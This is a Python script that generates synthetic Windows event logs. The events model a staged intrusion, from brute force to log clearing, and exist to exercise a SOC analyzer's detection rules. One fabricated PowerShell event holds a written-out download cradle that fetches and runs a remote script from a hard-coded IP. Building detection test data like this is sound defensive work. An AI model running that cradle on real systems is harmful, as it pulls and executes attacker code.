"""
Demo data generator for WinLog SOC Analyzer.

Produces a synthetic Windows event log scenario that triggers all 9 behavioral
correlation rules. No real system interaction — all events are fabricated dicts
in the same format that log_parser.py produces from a real .evtx file.

Usage:
    python3 generate_demo.py

Output:
    Terminal SOC report
    demo_report.html
    demo_report.json
"""

from datetime import datetime, timezone, timedelta
from event_classifier import classify_events
from correlator import correlate
from formatter import format_output, format_header, format_stage
from reporter import write_html
import json

# ---------------------------------------------------------------------------
# Attack scenario config
# ---------------------------------------------------------------------------
BASE_TIME    = datetime(2024, 6, 14, 8, 0, 0, tzinfo=timezone.utc)
ATTACKER_IP  = "185.220.101.47"   # external IP
LATERAL_IP   = "10.10.5.22"       # internal pivot host
DOMAIN       = "CORP"
DC           = "DC01.corp.local"
WORKSTATION  = "WS-FINANCE-04"
VICTIM_USER  = "jsmith"
ADMIN_USER   = "svc_backup"
NEW_ACCOUNT  = "support_svc"
NORMAL_USERS = ["arobinson", "mthompson", "lchen", "dwilson", "kpatel"]


def _ts(offset_seconds: float) -> tuple[str, float]:
    dt    = BASE_TIME + timedelta(seconds=offset_seconds)
    epoch = dt.timestamp()
    return dt.isoformat(), epoch


def _evt(event_id: int, offset: float, **kwargs) -> dict:
    ts, epoch = _ts(offset)
    base = {
        "event_id":        event_id,
        "timestamp":       ts,
        "timestamp_epoch": epoch,
        "computer":        DC,
        "provider":        "Microsoft-Windows-Security-Auditing",
        "channel":         "Security",
        "subject_user":    "",
        "target_user":     "",
        "target_domain":   DOMAIN,
        "source_ip":       "",
        "source_port":     "",
        "logon_type":      None,
        "process_name":    "",
        "command_line":    "",
        "service_name":    "",
        "task_name":       "",
        "group_name":      "",
        "raw_data":        {},
    }
    base.update(kwargs)
    return base


# ---------------------------------------------------------------------------
# Generate the full synthetic event timeline
# ---------------------------------------------------------------------------
def generate_events() -> list[dict]:
    events = []

    # ------------------------------------------------------------------
    # 08:00 – 08:15  Normal morning logon activity
    # ------------------------------------------------------------------
    for i, user in enumerate(NORMAL_USERS):
        t = i * 90
        events.append(_evt(4624, t, target_user=user, subject_user=user,
                           logon_type=2, computer=WORKSTATION,
                           source_ip=""))
        events.append(_evt(4672, t + 1, subject_user=user))
        events.append(_evt(4688, t + 5, subject_user=user,
                           process_name="C:\\Windows\\explorer.exe"))
        events.append(_evt(4768, t + 10, target_user=user, source_ip=LATERAL_IP))
        events.append(_evt(4769, t + 11, target_user=user, source_ip=LATERAL_IP))

    # ------------------------------------------------------------------
    # 08:16  Normal file access
    # ------------------------------------------------------------------
    for i in range(8):
        events.append(_evt(4663, 960 + i * 15, subject_user=NORMAL_USERS[0],
                           computer=WORKSTATION))

    # ------------------------------------------------------------------
    # 08:20  NTLM authentications (normal baseline)
    # ------------------------------------------------------------------
    for i in range(5):
        events.append(_evt(4776, 1200 + i * 20, target_user=NORMAL_USERS[i % len(NORMAL_USERS)],
                           source_ip=LATERAL_IP))

    # ------------------------------------------------------------------
    # 08:30  ATTACK BEGINS — Brute force from external IP
    #        20 failed logons in 45 seconds → triggers CORR-001
    # ------------------------------------------------------------------
    for i in range(20):
        events.append(_evt(4625, 1800 + i * 2.2,
                           target_user=VICTIM_USER,
                           source_ip=ATTACKER_IP,
                           source_port="51423",
                           logon_type=3))

    # ------------------------------------------------------------------
    # 08:31  Brute force succeeds — triggers CORR-002
    # ------------------------------------------------------------------
    events.append(_evt(4624, 1850,
                       target_user=VICTIM_USER,
                       subject_user=VICTIM_USER,
                       source_ip=ATTACKER_IP,
                       source_port="51423",
                       logon_type=3))

    # ------------------------------------------------------------------
    # 08:31  Special privileges assigned after network logon
    #        triggers CORR-005
    # ------------------------------------------------------------------
    events.append(_evt(4672, 1855,
                       subject_user=VICTIM_USER,
                       source_ip=ATTACKER_IP))

    # ------------------------------------------------------------------
    # 08:33  Kerberoasting — RC4 service ticket requests
    # ------------------------------------------------------------------
    for svc in ["svc_backup", "svc_sql", "svc_deploy"]:
        events.append(_evt(4769, 1980 + NORMAL_USERS.index("arobinson") * 2,
                           target_user=svc,
                           source_ip=ATTACKER_IP))

    # ------------------------------------------------------------------
    # 08:35  Lateral movement — explicit credentials then network logon
    #        triggers CORR-004
    # ------------------------------------------------------------------
    events.append(_evt(4648, 2100,
                       subject_user=VICTIM_USER,
                       target_user=ADMIN_USER,
                       source_ip=ATTACKER_IP,
                       computer=WORKSTATION))

    events.append(_evt(4624, 2130,
                       subject_user=VICTIM_USER,
                       target_user=ADMIN_USER,
                       source_ip=ATTACKER_IP,
                       logon_type=3,
                       computer=WORKSTATION))

    # ------------------------------------------------------------------
    # 08:38  Scheduled task created for persistence → triggers CORR-009
    # ------------------------------------------------------------------
    events.append(_evt(4698, 2280,
                       subject_user=ADMIN_USER,
                       task_name="\\Microsoft\\Windows\\UpdateHealth\\BackgroundDownload",
                       computer=WORKSTATION))

    # ------------------------------------------------------------------
    # 08:40  New service installed → triggers CORR-008
    # ------------------------------------------------------------------
    events.append(_evt(7045, 2400,
                       subject_user=ADMIN_USER,
                       service_name="WinHostSvc32",
                       computer=DC,
                       provider="Service Control Manager",
                       channel="System"))

    # ------------------------------------------------------------------
    # 08:42  Firewall rule added to allow C2 traffic
    # ------------------------------------------------------------------
    events.append(_evt(4946, 2520,
                       subject_user=ADMIN_USER,
                       computer=DC))

    # ------------------------------------------------------------------
    # 08:45  Backdoor account created + added to Administrators
    #        triggers CORR-003
    # ------------------------------------------------------------------
    events.append(_evt(4720, 2700,
                       subject_user=ADMIN_USER,
                       target_user=NEW_ACCOUNT,
                       computer=DC))

    events.append(_evt(4732, 2740,
                       subject_user=ADMIN_USER,
                       target_user=NEW_ACCOUNT,
                       group_name="Administrators",
                       computer=DC))

    # ------------------------------------------------------------------
    # 08:48  Registry modified for persistence
    # ------------------------------------------------------------------
    events.append(_evt(4657, 2880,
                       subject_user=NEW_ACCOUNT,
                       computer=DC))

    # ------------------------------------------------------------------
    # 08:50  New account logs on
    # ------------------------------------------------------------------
    events.append(_evt(4624, 3000,
                       subject_user=NEW_ACCOUNT,
                       target_user=NEW_ACCOUNT,
                       logon_type=3,
                       source_ip=ATTACKER_IP))

    events.append(_evt(4672, 3002,
                       subject_user=NEW_ACCOUNT))

    # ------------------------------------------------------------------
    # 08:55  PowerShell script block — encoded download cradle
    # ------------------------------------------------------------------
    events.append(_evt(4104, 3300,
                       subject_user=NEW_ACCOUNT,
                       command_line="IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.47/payload.ps1')",
                       computer=WORKSTATION,
                       provider="Microsoft-Windows-PowerShell",
                       channel="Microsoft-Windows-PowerShell/Operational"))

    # ------------------------------------------------------------------
    # 09:00  Audit policy changed to disable logging → triggers CORR-007
    # ------------------------------------------------------------------
    events.append(_evt(4719,
                       3600,
                       subject_user=NEW_ACCOUNT,
                       computer=DC))

    # ------------------------------------------------------------------
    # 09:02  Account lockouts from password spray (secondary wave)
    # ------------------------------------------------------------------
    for i, user in enumerate(NORMAL_USERS[:3]):
        events.append(_evt(4740, 3720 + i * 30,
                           target_user=user,
                           source_ip=ATTACKER_IP))

    # ------------------------------------------------------------------
    # 09:05  Audit log cleared — attacker covering tracks → triggers CORR-006
    # ------------------------------------------------------------------
    events.append(_evt(1102, 3900,
                       subject_user=NEW_ACCOUNT,
                       computer=DC))

    # ------------------------------------------------------------------
    # Sort by timestamp and return
    # ------------------------------------------------------------------
    events.sort(key=lambda e: e["timestamp_epoch"])
    return events


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    print()
    print("=" * 72)
    print("  WINLOG SOC ANALYZER — DEMO MODE")
    print("  Synthetic attack scenario: External brute force → lateral")
    print("  movement → persistence → defense evasion")
    print("=" * 72)
    print()

    format_header("SYNTHETIC DEMO — 2024-06-14 08:00–09:05 UTC")

    # Stage 1
    format_stage(1, 6, "Generating synthetic event timeline...")
    raw_events = generate_events()
    print(f"          {len(raw_events):,} events generated.\n")

    # Stage 2
    format_stage(2, 6, "Classifying events...")
    classified  = classify_events(raw_events)
    known_count = sum(1 for e in classified if e["known"])
    print(f"          {known_count:,} known / {len(classified) - known_count:,} unknown Event IDs.\n")

    # Stage 3
    format_stage(3, 6, "Running behavioral correlation rules...")
    findings = correlate(classified)
    print(f"          {len(findings)} finding(s) raised.\n")

    # Stage 4
    format_stage(4, 6, "Generating terminal report...")
    print()
    format_output(classified, findings)
    print()

    # Stage 5
    format_stage(5, 6, "Generating HTML report...")
    write_html("demo_report.html", "SYNTHETIC DEMO — 2024-06-14", classified, findings)
    print("          HTML report written to demo_report.html\n")

    # Stage 6
    format_stage(6, 6, "Exporting JSON report...")
    report = {
        "meta": {
            "generated_at":   datetime.now(timezone.utc).isoformat(),
            "source_file":    "SYNTHETIC DEMO",
            "tool":           "winlog-soc-analyzer",
            "note":           "All events are synthetic — generated for demonstration purposes only.",
            "total_events":   len(classified),
            "known_events":   known_count,
            "findings_count": len(findings),
        },
        "findings": findings,
        "events":   classified,
    }
    with open("demo_report.json", "w") as f:
        json.dump(report, f, indent=2)
    print("          JSON report written to demo_report.json\n")


if __name__ == "__main__":
    main()
